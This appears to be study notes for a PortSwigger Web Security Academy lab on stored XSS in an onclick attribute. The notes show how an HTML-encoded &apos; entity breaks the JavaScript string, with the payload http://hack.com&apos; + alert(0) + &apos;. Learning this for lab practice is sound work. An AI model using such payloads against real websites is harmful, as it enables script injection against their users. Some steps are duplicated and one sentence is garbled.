---
title: "Stored XSS in onclick with Full Encoding | PortSwigger"
description: >-
  Stored XSS in onclick with Full Encoding notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Stored XSS in onclick with Full Encoding

### Stored XSS Into onclick Event with Angle Brackets and Double Quotes HTML-encoded and Single Quotes and Backslash Escaped

{% embed URL="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-onclick-event-angle-brackets-double-quotes-HTML-encoded-single-quotes-backslash-escaped" %}

This lab contains an XSS vulnerability stored in the comment feature: the value of a field (name/author/website) is reused in a `onclick` attribute and encoded — `<` and `>` angle brackets and double quotes are HTML-encoded, while single quotes and backslashes are escaped.

Purpose: to submit a comment to execute `alert()` when clicking on the author's name.

<figure><img src="../../.gitbook/assets/{D37DD392-25AB-4F6C-B0D7-F76EAD107635}.png" alt=""><figcaption></figcaption></figure>

In the `website` area the page injects something like:

```javascript
onclick="var tracker={track(){}};tracker.track('http://test.com');"
```

Simple quotes are represented by the `&apos;` entity. Example:

```javascript
&apos;
```

* When `HTTP://hack.com&apos;test` is sent the `&apos;` page as an apostrophe (so the quote is present on the DOM side).

```javascript
<p>It&apos; a wonderfull day </p>
```

<figure><img src="../../.gitbook/assets/{5FCB113E-5D38-49FA-B930-31EE05DAE567}.png" alt=""><figcaption></figcaption></figure>

* Take advantage of the fact that `&apos;` becomes an apostrophe to break the JavaScript string and inject a calculation/concatenation that calls `alert()`.

<pre class="language-JavaScript"><code class="lang-JavaScript"><strong>HTTP://hack.com&#x26;apos;test
</strong></code></pre>

* When `HTTP://hack.com&apos;test` is sent the `&apos;` page as an apostrophe (so the quote is present on the DOM side).

<figure><img src="../../.gitbook/assets/{BC39CF56-05D4-442A-883A-9969D1E0BEFD}.png" alt=""><figcaption></figcaption></figure>

* Take advantage of the fact that `&apos;` becomes an apostrophe to break the JavaScript string and inject a calculation/concatenation that calls `alert()`.

```javascript
http://hack.com&apos; + alert(0) + &apos;
```

<figure><img src="../../.gitbook/assets/{9EAFA21C-34AD-4786-ADA5-15CDFA2742C0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{848510CE-C3F6-4174-A6F3-D1760A9C7438}.png" alt=""><figcaption></figcaption></figure>
